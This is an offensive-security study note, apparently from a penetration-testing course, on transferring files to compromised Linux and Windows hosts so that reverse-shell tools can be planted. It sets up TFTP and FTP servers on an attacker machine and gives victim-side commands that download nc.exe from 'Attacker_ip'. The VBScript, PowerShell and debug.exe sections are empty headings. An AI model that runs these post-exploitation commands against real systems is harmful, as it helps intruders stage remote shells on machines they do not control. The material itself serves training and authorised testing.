## 1. Goals
* To use legitimate administrative tools
* To upload reverse shell code to victim 

## 2. Linux victims
* To use pre-installed netcat, curl or wget

## 3. Windows victims
### 3.1 Use TFTP to transfer files 
* Pre-installed: Up to WinXP, 2003 
* UDP port 69.
* Need to install: Win7 and 2008 and above

In attacker, to install TFTP server in Kali
* mkdir /tftp
* atftpd --daemon --port 69 /tftp
* cp /usr/share/windows-binaries/nc.exe /tftp/

In victim, to get files from attacker 
* tftp -i Attacker_ip get nc.exe

### 3.2 Use FTP to transfer files 
* Default in most of Windows. But in interactive mode!
* Must use ftp -s:file_containing_ftp_commands
![image](https://user-images.githubusercontent.com/55306768/70625505-19456e80-1c55-11ea-9d72-06a90be7c29e.png)

In Attacker PC, to install ftp server
* apt-get update && apt-get install pure-ftpd

In Attacker PC, create "setup-ftp"
* #!/bin/bash
* groupadd ftpgroup
* useradd -g ftpgroup -d /dev/null -s /etc ftpuser
* pure-pw useradd ftpuser -u ftpuser -d /ftphome
* pure-pw mkdb
* cd /etc/pure-ftpd/auth/
* ln -s ../conf/PureDB 60pdb
* **mkdir -p /ftphome**
* chown -R ftpuser:ftpgroup /ftphome/
* /etc/init.d/pure-ftpd restart

In attacker PC, run "setup-ftp"
* chmod 755 setupftp.sh
* /setupftp.sh

In victim PC, use "echo" to create a file with FTP commands. Replace ftpuser/ftppassword. "bin" is binary mode.
* echo open attacker_ip 21> ftp.txt
* echo USER ftpuser >> ftp.txt
* echo ftppassword >> ftp.txt
* echo bin >> ftp.txt
* echo GET nc.exe >> ftp.txt
* echo bye >> ftp.txt
* ftp -v -n -s:ftp.txt

### 3.3 Use VBScript to transfer files

### 3.4 Use PowerShell to transfer files

### 3.5 Use debug.exe to transfer files
